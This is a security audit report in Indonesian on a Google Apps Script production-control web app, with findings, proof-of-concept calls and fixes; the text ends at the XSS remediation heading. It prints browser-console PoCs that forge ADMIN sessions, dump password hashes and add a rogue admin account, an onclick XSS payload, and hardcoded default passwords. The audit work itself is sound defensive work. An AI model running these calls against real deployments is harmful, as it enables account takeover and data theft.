# Audit Keamanan, Performa, dan Kualitas Kode — ULL Control System

**Tanggal audit:** 8 November 2026  
**Lingkup:** Seluruh source code di `C:\Users\IRUNG\ULLControlSystem`  
**Metode:** Static review, penelusuran referensi silang, dan verifikasi dokumentasi resmi Google Apps Script  
**Sifat laporan:** Read-only. Tidak ada source code yang diubah.  
**Tingkat risiko keseluruhan:** **KRITIS — jangan diekspos ke publik sebelum temuan P0 diperbaiki.**

---

## 1. Ringkasan Eksekutif

Aplikasi ini adalah web app Google Apps Script yang menggunakan Google Sheets sebagai database, dengan autentikasi sendiri (bukan Google Identity), session berbasis `CacheService`, dan komunikasi client-server melalui `google.script.run`.

Secara fungsional, struktur kode sudah cukup rapi: ada pemisahan modul, konstanta nama sheet/kolom, wrapper cache, `LockService`, audit log, validasi peran di banyak fungsi bisnis, dan penggunaan V8 runtime. Namun, ada satu masalah arsitektural yang membatalkan hampir seluruh kontrol keamanan yang sudah ada:

> **Semua fungsi top-level di project ini dapat dipanggil dari browser melalui `google.script.run`, termasuk fungsi internal seperti `createSession`, `setCache`, `getSheetData`, `appendRow`, `updateRow`, dan `installDatabase`.**

Akibatnya, siapa pun yang bisa membuka web app dapat:

1. Membuat session ADMIN tanpa password.
2. Membaca seluruh sheet `USERS`, termasuk password hash dan salt.
3. Menulis atau mengubah data di sheet mana pun, termasuk membuat akun admin baru.
4. Memicu penutupan produksi otomatis dan manipulasi data produksi.
5. Membaca log internal melalui fungsi debug.

Karena `appsscript.json` memakai `"access": "ANYONE"` dan `"executeAs": "USER_DEPLOYING"`, dampaknya tidak hanya terbatas pada satu user: **setiap akun Google yang memiliki URL web app dapat memicu eksekusi dengan identitas dan kuota owner spreadsheet.** Perlu dicatat: `ANYONE` berarti “any logged-in user”, bukan anonymous; anonymous adalah `ANYONE_ANONYMOUS`. Meskipun demikian, kombinasi `ANYONE` + RPC tanpa allowlist tetap sangat berbahaya.

### 1.1 Temuan paling kritis

| Peringkat | Temuan | Severity | Dampak utama |
|---|---|---|---|
| 1 | RPC surface tanpa allowlist (`createSession`, `setCache`, `getSheetData`, `appendRow`, `updateRow`, dll.) | **Critical** | Auth bypass, pencurian hash password, manipulasi database, backdoor admin |
| 2 | Default credentials `admin123` / `op123` di `Setup.js` | **Critical** | Kompromi akun admin/operator jika password belum diganti |
| 3 | Deployment `ANYONE` + `USER_DEPLOYING` | **Critical** | Siapa pun dengan akun Google dapat membuka app; semua eksekusi memakai identitas/kuota owner |
| 4 | Stored XSS melalui WO Number dan `innerHTML` mentah | **High** | Pencurian token dari `sessionStorage`, eksekusi aksi atas nama korban |
| 5 | Formula injection ke Google Sheets | **High** | Exfiltration data, link phishing, resource exhaustion |
| 6 | Silent write failure di layer database | **High** | Data “berhasil” disimpan padahal hilang; audit trail tidak lengkap |
| 7 | `upsertHistorySummary` menimpa sesi WO yang sama di hari yang sama | **High** | Total produksi/history salah |
| 8 | `startProduction` menutup produksi aktif sebelum validasi WO baru | **High** | Produksi berjalan berhenti otomatis tanpa persetujuan operator |
| 9 | `changeProductionStatus` menerima status arbitrer | **High** | Status produksi dan history bisa dikorupsi |
| 10 | Koreksi menghapus baris log permanen tanpa `ORIGINAL_LOG_ID` | **High** | Audit trail produksi hilang, tidak bisa direkonstruksi |

**Total temuan:** 3 Critical, 12 High, 16 Medium, 12 Low (43 temuan terklasifikasi), ditambah analisis OAuth/deployment, performa/kuota, error handling, dan rekomendasi refactor.

### 1.2 Positif yang perlu dipertahankan

- Tidak ditemukan `UrlFetchApp`, API key, private key, Bearer token, atau kredensial cloud hardcoded.
- Tidak ditemukan `eval`, `new Function`, atau `document.write`.
- `withLock()` sudah digunakan pada operasi tulis utama.
- Ada pemisahan `SHEET_NAMES` dan `COLS`, cache layer, dan audit log.
- Sebagian besar fungsi bisnis sudah memanggil `securityCheck()` dengan role yang sesuai.
- Hampir semua halaman HTML sudah memakai `Helpers.escapeHtml()`; masalah XSS terisolasi di beberapa titik.
- V8 runtime dan `exceptionLogging: STACKDRIVER` sudah aktif.
- Client memakai `sessionStorage`, bukan `localStorage`, dan tidak menaruh token di URL.
- Desain polling sudah memakai `setTimeout` berantai (tidak menumpuk request) dan idle slowdown.

### 1.3 Rekomendasi utama

1. **Bekukan akses publik** sampai P0 selesai: ubah `access` menjadi `DOMAIN` atau `MYSELF`, dan hapus `ALLOWALL`.
2. **Perbaiki RPC surface** dengan menamai seluruh fungsi internal berakhiran `_` atau memindahkannya ke dalam IIFE/namespace; hanya sisakan API publik yang tervalidasi.
3. **Rotasi semua password default** dan hapus seeding default dari `installDatabase()`.
4. **Tambahkan allowlist test** yang gagal jika ada fungsi internal tanpa suffix `_` yang terekpos.
5. **Perbaiki XSS dan formula injection** sebelum mengizinkan input WO dari user.
6. **Perbaiki integritas data**: history summary, koreksi, dan start production.

---

## 2. Lingkup, Metode, dan Batasan

### 2.1 File yang direview

- **Backend JavaScript (16 file):** `Code.js`, `Auth.js`, `Session.js`, `Security.js`, `Cache.js`, `Database.js`, `Setup.js`, `Utils.js`, `Production.js`, `Correction.js`, `Status.js`, `ULLcontrol.js`, `WOMaster.js`, `Dashboard.js`, `History.js`, `Menu.js`.
- **Client HTML (17 file):** `Index.html`, `CommonJS.html`, `Components.html`, `Styles.html`, `AdminLogin.html`, `OperatorLogin.html`, `MonitoringLogin.html`, `DashboardAdmin.html`, `DashboardOperator.html`, `DashboardMonitoring.html`, `WORegistration.html`, `ULLControl.html`, `ProductionStatus.html`, `ControlInput.html`, `HourlyHistory.html`, `DailyHistory.html`, `WOProgressHistory.html`.
- **Konfigurasi (2 file):** `appsscript.json`, `.clasp.json`.

### 2.2 Yang dilakukan

- Membaca seluruh source code dan menelusuri alur data dari client ke server.
- Mencari pola kredensial, token, API key, `UrlFetchApp`, `eval`, dan fungsi top-level.
- Memetakan fungsi yang dapat dipanggil melalui `google.script.run`.
- Memeriksa pola akses Spreadsheet di dalam loop, `setValue`, `flush`, dan full-sheet scan.
- Memeriksa pola error handling, silent catch, dan validasi input.
- Memverifikasi perilaku `google.script.run`, `Date`, `CacheService`, dan OAuth scope dari dokumentasi resmi Google.

### 2.3 Batasan

- Tidak ada eksekusi kode terhadap deployment nyata, tidak ada akses ke spreadsheet produksi, dan tidak ada uji penetrasi aktif.
- Temuan RPC adalah temuan statis berdasarkan perilaku resmi `google.script.run`; eksploitasi aktual tetap bergantung pada akses ke URL web app.
- Nomor baris mengacu pada kondisi file saat audit. Setelah refactor, nomor baris dapat berubah.
- Laporan ini tidak menggantikan penetration test, code review berpasangan, atau audit kepatuhan formal.

---

## 3. Arsitektur Singkat dan Alur Kepercayaan

```
Browser (HTML/JS)
  │
  ├─ google.script.run.<namaFungsi>(...)
  │       │
  │       ▼
  │  Fungsi top-level di .js  ◄── SEMUA fungsi top-level terekpos
  │       │
  │       ├─ securityCheck(token, requestId, roles)
  │       │       └─ validateSession(token) → CacheService "SESSION_<token>"
  │       │
  │       ├─ withLock(callback) → LockService.getScriptLock()
  │       │
  │       └─ Database.js → SpreadsheetApp → Google Sheets
  │
  └─ sessionStorage: ull_token, ull_user
```

### 3.1 Model kepercayaan saat ini

- **Identitas Google tidak dipakai untuk otorisasi.** Aplikasi tidak memanggil `Session.getActiveUser().getEmail()`; otorisasi sepenuhnya bergantung pada token yang dibuat `doLogin`.
- **Token disimpan di `CacheService`**, bukan di database. Cache bisa hilang kapan saja; ini fail-closed untuk user, tetapi tidak memberikan revocation yang deterministik.
- **Semua eksekusi berjalan sebagai owner deploy** (`USER_DEPLOYING`), sehingga scope Spreadsheet yang diberikan adalah milik owner, bukan milik user yang mengakses.
- **Tidak ada API gateway/allowlist.** `google.script.run` memanggil fungsi berdasarkan nama; fungsi top-level apa pun bisa dipanggil jika namanya diketahui atau ditebak.

### 3.2 Data utama

| Sheet | Fungsi | Catatan |
|---|---|---|
| `USERS` | Kredensial, role, status | Menyimpan `PASSWORD_HASH` dan `SALT` |
| `PRODUCTION_RUN` | Sesi produksi aktif | Satu baris `RUNNING` per sesi |
| `PRODUCTION_LOG` | Log per ULL | Satu baris per ULL yang diproses |
| `HISTORY_SUMMARY` | Ringkasan history | Tidak memiliki `RUN_ID`; rawan duplikasi/overwrite |
| `WO_MASTER` | Master WO dan actual | Sumber status WO |
| `CORRECTION_LOG` | Audit koreksi | `ORIGINAL_LOG_ID` saat ini dikosongkan |
| `AUDIT_LOG`, `AUTH_LOG` | Audit operasional/auth | Bisa gagal secara silent |

---

## 4. Temuan Kritis (P0)

### C-01 — RPC surface tanpa allowlist: auth bypass, credential disclosure, dan manipulasi database

**Severity:** Critical  
**Lokasi:**
- `Session.js:37-51` — `createSession(user)` top-level, tanpa autentikasi
- `Cache.js:24-47` — `getCache`, `setCache`, `removeCache` top-level
- `Database.js:55-101` — `getSheetData`, `appendRow`, `appendRows`, `updateRow` top-level
- `Setup.js:8-96` — `installDatabase()` top-level
- `Production.js:161-219` — `reconcileGhostProductions()` top-level
- `WOMaster.js:409-473` — `syncWOActuals()` top-level
- `ULLcontrol.js:190-196` — `debugULLControlLog()` top-level
- `Code.js:25-56` — `changeUserPassword()` top-level (memang memakai auth, tetapi tetap bagian dari surface)

**Bukti**

`google.script.run` dapat memanggil **semua fungsi yang dideklarasikan di top-level script**, bukan hanya fungsi yang dipanggil dari HTML. Dokumentasi Google menyatakan bahwa user yang memeriksa source code dapat menemukan nama fungsi meskipun fungsi tersebut tidak dipanggil oleh halaman. Fungsi yang namanya berakhiran `_` dianggap private dan tidak dapat dipanggil dari client.

Saat ini tidak ada satu pun fungsi internal di atas yang memakai suffix `_`. Akibatnya, dari console browser pada halaman web app, pemanggilan berikut adalah permintaan RPC yang valid:

```js
// PoC defensif — jalankan hanya di lingkungan uji, bukan produksi.
google.script.run
  .withSuccessHandler(console.log)
  .createSession({ id: 'U-ADMIN', name: 'audit', role: 'ADMIN' });
```

`createSession()` tidak memeriksa password, tidak memeriksa apakah user ada, dan tidak memeriksa status user. Fungsi ini langsung membuat token dan menyimpannya di cache:

```js
// Session.js:37-51
function createSession(user) {
  const token = generateSessionToken();
  const sessionData = {
    token: token,
    userId: user.id,
    userName: user.name,
    role: user.role
  };
  setCache('SESSION_' + token, sessionData, timeoutSecs);
  return sessionData;
}
```

Token tersebut kemudian lolos `securityCheck()` karena `validateSession()` hanya membaca cache:

```js
// Session.js:19-28
function validateSession(token) {
  if (!token) return null;
  const session = getCache('SESSION_' + token);
  if (session) return session;
  return null;
}
```

Selain `createSession`, penyerang dapat memakai `setCache` untuk memalsukan token yang sudah diketahui:

```js
google.script.run.setCache(
  'SESSION_' + 'A'.repeat(64),
  { userId: 'U-ADMIN', userName: 'audit', role: 'ADMIN' },
  3600
);
```

Dengan token tersebut, seluruh API ADMIN dapat dipanggil. Bahkan tanpa itu, fungsi DAL berikut sudah cukup untuk kompromi total:

```js
google.script.run
  .withSuccessHandler(console.log)
  .getSheetData('USERS'); // mengembalikan hash + salt seluruh user

google.script.run
  .withSuccessHandler(console.log)
  .updateRow('USERS', 0, { 2: '<hash-baru>', 3: '<salt-baru>' }); // menimpa password admin

google.script.run
  .withSuccessHandler(console.log)
  .appendRow('USERS', ['U-EVIL', 'evil@example.com', '<hash>', '<salt>', 'Evil', 'ADMIN', 'ACTIVE', '2026-11-08']);
```

`appendRow` dan `updateRow` tidak memiliki autentikasi maupun validasi nama sheet/kolom. Penyerang dapat menulis ke `USERS`, `CONFIG`, `PRODUCTION_RUN`, `HISTORY_SUMMARY`, atau sheet lain.

Fungsi lain yang juga terekpos tanpa auth:

- `installDatabase()` — jika `USERS` masih kosong, membuat akun default `admin@kompl.com` / `admin123` dan `op@kompl.com` / `op123`.
- `reconcileGhostProductions(null, null)` — menutup semua sesi `RUNNING` kecuali yang terbaru.
- `syncWOActuals(woNumber)` — menghitung ulang dan menulis `WO_MASTER`.
- `debugULLControlLog()` — mengembalikan baris terakhir `ULL_CONTROL_LOG`.
- `getCache('ULL_WO_MASTER')` — membaca cache bisnis.
- `removeCache('SESSION_...')` — logout paksa/DoS.
- `hashPassword(password, salt)` — oracle CPU 1.000 iterasi SHA-256; bisa dipakai untuk DoS kuota.

**Dampak**

- **Auth bypass total**: tidak perlu password untuk menjadi ADMIN.
- **Credential disclosure**: seluruh hash dan salt `USERS` dapat dibaca, lalu di-crack offline.
- **Database takeover**: akun admin baru dapat dibuat, password admin dapat diubah, data produksi dapat dimanipulasi.
- **Business disruption**: produksi dapat ditutup paksa, status diubah, cache dibersihkan, semua client dipaksa refresh.
- **Audit bypass**: penyerang dapat menulis ke `AUDIT_LOG`/`AUTH_LOG` atau menghapus cache untuk menyamarkan jejak.

**Remediasi**

**Langkah 1 — hotfix segera (0–1 hari):** ubah semua fungsi internal menjadi private dengan suffix `_`, lalu update seluruh pemanggilnya. Contoh:

```js
// Sebelum
function createSession(user) { ... }
function getSheetData(sheetName) { ... }
function appendRow(sheetName, rowData) { ... }

// Sesudah
function createSession_(user) { ... }
function getSheetData_(sheetName) { ... }
function appendRow_(sheetName, rowData) { ... }
```

Daftar minimum yang harus diberi suffix `_`:

| File | Fungsi |
|---|---|
| `Session.js` | `generateSessionToken`, `validateSession`, `checkSessionFast`, `createSession`, `destroySession` |
| `Security.js` | `securityCheck`, `markRequestProcessed`, `logAction`, `logAuthAction`, `hashPassword`, `generateSalt` |
| `Cache.js` | `getCache`, `setCache`, `removeCache`, `getDataVersionInternal`, `incrementDataVersion` |
| `Database.js` | `getSpreadsheet`, `getSheet`, `getSheetData`, `appendRow`, `appendRows`, `updateRow`, `getConfig`, `getConfigValue`, `getMasterArticles`, `withLock` |
| `Utils.js` | seluruh helper (`formatTz`, `formatDate`, `sanitize`, `generateId`, dll.) |
| `Setup.js` | `installDatabase` |
| `Production.js` | `getActiveProduction`, `reconcileGhostProductions` |
| `Status.js` | `changeProductionStatus`, `upsertHistorySummary`, `finalizeHistorySummaryStatus` |
| `WOMaster.js` | `getWOMasterData`, `migrateToWOMaster`, `syncWOActuals` |
| `ULLcontrol.js` | `debugULLControlLog` (hapus saja) |
| `Menu.js` | semua `menu*`, `promptChangePassword`, `migrateToWOMaster` (menu item disesuaikan) |
| `Code.js` | `include` |

Catatan: `onOpen`, `doGet`, `doLogin`, `doLogout`, dan fungsi API publik tetap top-level. `onOpen` adalah simple trigger dan harus tetap bernama `onOpen`.

**Langkah 2 — arsitektur target:** gunakan satu dispatcher publik dan simpan seluruh handler di dalam IIFE/objek yang tidak diekspos:

```js
// Api.js — hanya fungsi `api` yang top-level.
const ApiHandlers = Object.freeze({
  getDashboardData: (token) => getDashboardData_(token),
  startProduction: (token, requestId, payload) => startProduction_(token, requestId, payload),
  processULL: (token, requestId, payload) => processULL_(token, requestId, payload),
  // ...
});

function api(token, action, payload) {
  const handler = ApiHandlers[action];
  if (!handler) throw new Error('Aksi tidak dikenal.');
  return handler(token, payload);
}
```

Dengan pola ini, `google.script.run.api(token, 'startProduction', payload)` menjadi satu-satunya pintu masuk. Fungsi `getDashboardData_`, `startProduction_`, dan seterusnya tidak terlihat oleh client.

**Langkah 3 — test allowlist:** tambahkan test statis/regresi yang memastikan hanya nama fungsi yang diizinkan yang top-level. Contoh pendekatan di Node/Jest dengan parser sederhana, atau script `grep` di CI:

```bash
# Gagal jika ada deklarasi fungsi top-level yang tidak diizinkan dan tidak berakhiran "_"
grep -RhoE '^function [A-Za-z0-9_]+' *.js \
  | awk '{print $2}' \
  | grep -vE '^(doGet|doLogin|doLogout|checkDataVersion|api|onOpen)$' \
  | grep -vE '_$' \
  && exit 1 || exit 0
```

**Langkah 4 — pertahanan berlapis:** jangan mengandalkan pembatasan `access` saja. Tetap lakukan allowlist, validasi peran, validasi input, dan audit.

---

### C-02 — Default credentials hardcoded di `Setup.js`

**Severity:** Critical (conditional, jika password belum dirotasi)  
**Lokasi:** `Setup.js:54-82`, khususnya:
- `Setup.js:58` — `hashPassword('admin123', salt)`
- `Setup.js:71` — `hashPassword('op123', opSalt)`
- `Setup.js:60-61` — akun `admin@kompl.com`
- `Setup.js:73-74` — akun `op@kompl.com`

**Bukti**

```js
// Setup.js:54-82
const usersSheet = ss.getSheetByName('USERS');
if (usersSheet.getLastRow() === 1) {
  const salt = generateSalt();
  const hash = hashPassword('admin123', salt);
  usersSheet.appendRow([
    'U-ADMIN', 'admin@kompl.com', hash, salt,
    'Administrator', 'ADMIN', 'ACTIVE', new Date()
  ]);

  const opSalt = generateSalt();
  const opHash = hashPassword('op123', opSalt);
  usersSheet.appendRow([
    'U-OP', 'op@kompl.com', opHash, opSalt,
    'Operator', 'OPERATOR', 'ACTIVE', new Date()
  ]);
}
```

**Dampak**

- Jika `installDatabase()` pernah dijalankan dan password tidak diganti, siapa pun yang mengetahui email default dapat login sebagai ADMIN/OPERATOR.
- Karena `installDatabase()` juga terekpos via RPC (lihat C-01), penyerang dapat memanggilnya saat `USERS` kosong untuk “menyemai” akun default, lalu login.
- Password default sering bocor melalui dokumentasi, screenshot, atau repo; risiko takeover sangat tinggi.

**Remediasi**

1. **Hapus** pembuatan akun default dari `installDatabase()`. Ganti dengan salah satu opsi:
   - Generate password acak sekali pakai, tampilkan hanya di log/UI setup, dan paksa ganti saat login pertama.
   - Minta admin membuat akun pertama melalui menu spreadsheet setelah setup.
   - Gunakan setup token satu kali yang disimpan di `PropertiesService` dan diverifikasi sebelum seeding.
2. Tambahkan kolom `MUST_CHANGE_PASSWORD` (boolean) di `USERS`. Jika `true`, `doLogin` hanya boleh mengembalikan halaman “ganti password” dan tidak boleh membuat session penuh.
3. Rotasi password akun yang sudah ada **sekarang**. Periksa `USERS` untuk `admin@kompl.com` dan `op@kompl.com`.
4. Tambahkan audit log untuk pembuatan akun pertama.
5. Jangan pernah menaruh password default di source code, README, atau komentar.

**Contoh perbaikan setup:**

```js
function installDatabase_() {
  // ... pembuatan sheet ...
  const usersSheet = ss.getSheetByName('USERS');
  if (usersSheet.getLastRow() === 1) {
    const bootstrap = createBootstrapAdmin_(); // password acak, MUST_CHANGE_PASSWORD = TRUE
    usersSheet.appendRow(bootstrap);
    console.log('Bootstrap admin dibuat. Password sementara: ' + bootstrap.tempPassword);
  }
}
```

---

### C-03 — Deployment `ANYONE` + `USER_DEPLOYING`: siapa pun yang login Google dapat memicu eksekusi sebagai owner

**Severity:** Critical  
**Lokasi:** `appsscript.json:6-9`

```json
"webapp": {
  "executeAs": "USER_DEPLOYING",
  "access": "ANYONE"
}
```

**Bukti dan koreksi istilah**

Dokumentasi manifest Apps Script:
- `ANYONE` = **any logged-in user**.
- `ANYONE_ANONYMOUS` = **any user, even if not logged in**.
- `USER_DEPLOYING` = web app berjalan sebagai user yang melakukan deploy (owner).
- `USER_ACCESSING` = web app berjalan sebagai user yang mengakses.

Jadi, `ANYONE` bukan anonymous, tetapi tetap berarti **siapa pun yang memiliki akun Google dan mengetahui URL** dapat membuka aplikasi. Karena `executeAs` adalah `USER_DEPLOYING`, seluruh panggilanSpreadsheet, cache, dan quota berjalan atas nama owner.

**Dampak**

- URL web app dapat dibagikan/ditemukan; siapa pun dengan akun Google dapat mencoba login atau memanggil RPC.
- Semua user berbagi kuota dan izin owner: 30 eksekusi simultan per user efektif menjadi 30 untuk seluruh pengguna, dan scope Spreadsheet adalah scope owner.
- Serangan RPC (C-01) dapat dilakukan oleh siapa pun yang bisa membuka halaman, bukan hanya user internal.
- Jika owner memiliki akses ke spreadsheet lain, bug yang memungkinkan `openById`/arbitrary sheet dapat memperluas dampak. Saat ini `SPREADSHEET_ID` kosong dan `getActiveSpreadsheet()` dipakai, tetapi prinsip least privilege tetap berlaku.

**Remediasi**

1. **Segera** ubah `access` menjadi `DOMAIN` (jika semua user berada di Google Workspace yang sama) atau `MYSELF` untuk uji internal.
2. Jika aplikasi harus diakses dari luar domain, gunakan backend/identity provider yang tepat (Firebase Authentication, Identity Platform, Cloud Run + IAP), bukan `ANYONE` dengan autentikasi sendiri di Apps Script.
3. Pertahankan `USER_DEPLOYING` hanya jika otorisasi aplikasi kuat dan scope minimal. Jika memakai `USER_ACCESSING`, setiap user harus punya akses langsung ke spreadsheet; ini biasanya tidak praktis untuk aplikasi operator.
4. Tambahkan allowlist email/domain di server (bukan hanya UI) jika memakai `ANYONE`.
5. Monitor `My Executions` dan quota; buat alert untuk lonjakan eksekusi.

**Contoh manifest yang lebih aman:**

```json
{
  "timeZone": "Asia/Jakarta",
  "dependencies": {},
  "exceptionLogging": "STACKDRIVER",
  "runtimeVersion": "V8",
  "oauthScopes": [
    "https://www.googleapis.com/auth/spreadsheets.currentonly",
    "https://www.googleapis.com/auth/script.container.ui"
  ],
  "webapp": {
    "executeAs": "USER_DEPLOYING",
    "access": "DOMAIN"
  }
}
```

Catatan: `spreadsheets.currentonly` hanya cocok jika script bound dan hanya mengakses spreadsheet container. Jika `SpreadsheetApp.openById()` digunakan, ganti dengan `https://www.googleapis.com/auth/spreadsheets`. Uji di salinan project karena explicit `oauthScopes` menggantikan auto-detection.

---

## 5. Temuan High

### H-01 — Login enumeration: status dan role diperiksa sebelum password

**Severity:** High  
**Lokasi:** `Auth.js:43-56`

**Bukti**

```js
// Auth.js:43-56
if (!matchedUser) {
  logAuthAction(null, 'LOGIN_FAILED', 'Email tidak ditemukan: ' + email);
  throw new Error('Email atau password salah.');
}

if (matchedUser.status !== 'ACTIVE') {
  logAuthAction(matchedUser, 'LOGIN_FAILED', 'User inactive');
  throw new Error('Akun Anda tidak aktif.');
}

if (requiredRole && matchedUser.role !== requiredRole.toUpperCase()) {
  logAuthAction(matchedUser, 'LOGIN_FAILED', 'Role mismatch. Expected ' + requiredRole + ' but got ' + matchedUser.role);
  throw new Error('Akses ditolak. Anda login di halaman yang salah untuk peran Anda.');
}

// Password baru diverifikasi di sini (baris 58-65)
```

**Dampak**

- Penyerang dapat membedakan:
  - email tidak terdaftar → “Email atau password salah.”
  - email terdaftar tetapi nonaktif → “Akun Anda tidak aktif.”
  - email terdaftar dengan role berbeda → “Akses ditolak...”.
- Ini memungkinkan enumerasi akun, role, dan status keaktifan tanpa mengetahui password.
- `requiredRole` dikirim dari client; penyerang dapat memanggil `doLogin(email, password, null)` untuk melewati pemeriksaan halaman. Ini tidak menaikkan privilege (role tetap dari database), tetapi menunjukkan bahwa `requiredRole` bukan kontrol keamanan.
- Lockout berbasis email (`Auth.js:16-21`) memungkinkan **account lockout DoS**: 5 password salah untuk email yang diketahui akan mengunci akun tersebut selama 15 menit. Karena tidak ada pembatasan per IP, penyerang dapat mengulanginya.

**Remediasi**

1. Verifikasi password **sebelum** mengungkap status/role.
2. Gunakan pesan generik yang sama untuk semua kegagalan pra-password.
3. Untuk email yang tidak ditemukan, tetap hitung hash dummy dengan salt acak agar waktu respons mirip.
4. Setelah password benar, baru beri pesan spesifik (mis. akun nonaktif atau role salah) — ini tidak membocorkan informasi kepada orang tanpa password.
5. Tambahkan rate limit per kombinasi email + identitas Google (jika tersedia) dan backoff eksponensial.
6. Jangan gunakan `requiredRole` sebagai kontrol keamanan; server tetap harus memeriksa role di setiap fungsi.

**Contoh perbaikan:**

```js
function doLogin(email, password, requiredRole) {
  email = sanitize(email).toLowerCase().substring(0, 254);
  password = String(password || '').substring(0, 200);
  if (!email || !password) throw new Error('Email dan password wajib diisi.');

  const user = findUserByEmail_(email);
  const salt = user ? user.salt : DUMMY_SALT;
  const expected = user ? user.hash : DUMMY_HASH;
  const actual = hashPassword_(password, salt);
  const passwordOk = timingSafeEqual_(actual, expected);

  if (!user || !passwordOk) {
    incrementLoginFailure_(email);
    logAuthAction_(user, 'LOGIN_FAILED', 'Invalid credentials');
    throw new Error('Email atau password salah.');
  }

  if (String(user.status).toUpperCase() !== 'ACTIVE') {
    logAuthAction_(user, 'LOGIN_FAILED', 'Inactive account');
    throw new Error('Akun tidak dapat digunakan.');
  }

  const session = createSession_(user);
  logAuthAction_(user, 'LOGIN', 'Berhasil login');
  return { success: true, user: session };
}
```

`timingSafeEqual_` dapat diimplementasikan dengan loop XOR agar tidak short-circuit:

```js
function timingSafeEqual_(a, b) {
  const x = String(a), y = String(b);
  if (x.length !== y.length) return false;
  let diff = 0;
  for (let i = 0; i < x.length; i++) diff |= x.charCodeAt(i) ^ y.charCodeAt(i);
  return diff === 0;
}
```

---

### H-02 — Session tidak dapat dicabut; status dan role tidak divalidasi ulang

**Severity:** High  
**Lokasi:**
- `Session.js:19-28` — `validateSession` hanya membaca cache
- `Session.js:37-51` — session hanya menyimpan `userId`, `userName`, `role`
- `Code.js:25-55` — `changeUserPassword` tidak menghapus session
- `Menu.js:112-137` — `menuDisableAccount` tidak menghapus session

**Bukti**

`validateSession()` tidak pernah membaca ulang `USERS` dan tidak memeriksa apakah user masih `ACTIVE` atau role-nya masih sama. Session hanya berisi snapshot role saat login. Jika admin menonaktifkan user atau menurunkan role, token lama tetap berlaku sampai TTL cache habis (default 3.600 detik).

`changeUserPassword()` hanya mengganti `SALT` dan `PASSWORD_HASH`; tidak ada `destroySession` atau mekanisme revocation. `menuDisableAccount()` hanya mengubah kolom `STATUS` menjadi `INACTIVE`.

**Dampak**

- Token yang dicuri tetap valid hingga 1 jam, bahkan setelah korban mengganti password.
- User yang dinonaktifkan/di-demote tetap bisa melakukan aksi sesuai role lamanya sampai session kedaluwarsa.
- Tidak ada cara “logout dari semua perangkat”.
- Jika `CacheService` menyimpan session lebih lama karena config `SESSION_TIMEOUT` diubah, risiko makin besar.

**Remediasi**

1. Tambahkan `AUTH_VERSION` (integer) di `USERS` atau `USER_AUTH` sheet.
2. Simpan `authVersion` di session saat login.
3. Di `validateSession`, bandingkan `session.authVersion` dengan versi user saat ini. Jika berbeda, tolak.
4. Saat password berubah, akun dinonaktifkan, atau role berubah, increment `AUTH_VERSION` dan set penanda revocation di cache.
5. Untuk revocation segera tanpa membaca seluruh `USERS` tiap request, gunakan cache `REVOKED_BEFORE_<userId>` berisi timestamp. Session menyimpan `createdAt`; jika `createdAt < revokedBefore`, tolak.
6. Tambahkan `logoutAll(userId)` yang menghapus semua token user. Jika tidak bisa enumerate token, gunakan `AUTH_VERSION` + `REVOKED_BEFORE`.
7. Tambahkan idle timeout dan absolute timeout terpisah; jangan hanya mengandalkan TTL cache.

**Contoh perbaikan:**

```js
// Session.js
function createSession_(user) {
  const token = generateSessionToken_();
  const sessionData = {
    token,
    userId: user.id,
    userName: user.name,
    role: user.role,
    authVersion: Number(user.authVersion || 1),
    createdAt: Date.now()
  };
  setCache_('SESSION_' + token, sessionData, getSessionTimeout_());
  return sessionData;
}

function validateSession_(token) {
  if (!token) return null;
  const session = getCache_('SESSION_' + token);
  if (!session) return null;

  const revokedBefore = Number(getCache_('REVOKED_BEFORE_' + session.userId) || 0);
  if (revokedBefore && Number(session.createdAt) < revokedBefore) return null;

  const currentVersion = Number(getCache_('AUTH_VERSION_' + session.userId) || session.authVersion);
  if (currentVersion !== Number(session.authVersion)) return null;

  return session;
}

function revokeUserSessions_(userId) {
  setCache_('REVOKED_BEFORE_' + userId, Date.now(), 21600);
  incrementAuthVersion_(userId);
}
```

Catatan: karena `setCache`/`getCache` akan menjadi private setelah C-01 diperbaiki, attacker tidak bisa memalsukan `REVOKED_BEFORE`/`AUTH_VERSION`. Tetap gunakan data dari `USERS` sebagai sumber kebenaran untuk perubahan role/status.

---

### H-03 — Stored XSS melalui WO Number dan `innerHTML` mentah

**Severity:** High  
**Lokasi:**
- `WORegistration.html:247` — `onclick="UI.deleteWO('${wo.id}', '${wo.woNumber}')"`
- `ULLControl.html:249-250` — `p.ArticleName`, `p.ArticleNumber`, `p.WONumber` dimasukkan ke `innerHTML`
- `WOMaster.js:102` — `sanitize(input.woNumber)` hanya `trim()`
- `Utils.js:94-97` — `sanitize` hanya `String(str).trim()`

**Bukti**

Di `WORegistration.html`, WO Number di-escape saat ditampilkan di `<td>` (baris 224), tetapi **tidak** di-escape saat dimasukkan ke atribut `onclick`:

```html
<!-- WORegistration.html:247 -->
<button class="btn"
  onclick="UI.deleteWO('${wo.id}', '${wo.woNumber}')"
  title="Hapus WO">
```

`registerWO()` hanya memanggil `sanitize()` yang melakukan `trim()`, tanpa validasi format:

```js
// WOMaster.js:99-107
const woNumber = sanitize(input.woNumber);
...
if (!woNumber) throw new Error('WO Number wajib diisi.');
```

Jika WO Number berisi `');alert(document.domain);//`, HTML yang dihasilkan menjadi:

```html
<button onclick="UI.deleteWO('WO-...', '');alert(document.domain);//')">
```

Browser akan mengeksekusi JavaScript tersebut saat tombol diklik. Karena aplikasi menyimpan token di `sessionStorage`, script yang berjalan di origin yang sama dapat membaca `sessionStorage.getItem('ull_token')` dan memanggil `google.script.run` atas nama korban.

Di `ULLControl.html`, data produksi dimasukkan mentah:

```js
// ULLControl.html:249-250
'<div ...>' + p.ArticleName + ' ... ' + p.ArticleNumber + '</div>' +
'<div ...>WO : ' + p.WONumber + ' | SESI : ' + sessionActual + ' / ' + sessionTarget + ' Box ...</div>'
```

`p.WONumber` berasal dari WO yang diinput admin; `p.ArticleName`/`p.ArticleNumber` berasal dari master article. Jika salah satu nilai mengandung HTML/JS, XSS terjadi di halaman operator.

**Dampak**

- Stored XSS di halaman admin (WORegistration) dan operator (ULLControl).
- Pencurian token `sessionStorage` → impersonasi user.
- Eksekusi aksi `google.script.run` sebagai korban (start/end production, correction, perubahan WO).
- Persistence: payload tersimpan di sheet dan dieksekusi setiap halaman dirender.
- Dengan C-01, XSS bahkan tidak diperlukan untuk kompromi; tetapi setelah C-01 diperbaiki, XSS tetap menjadi jalur eskalasi yang serius.

**Remediasi**

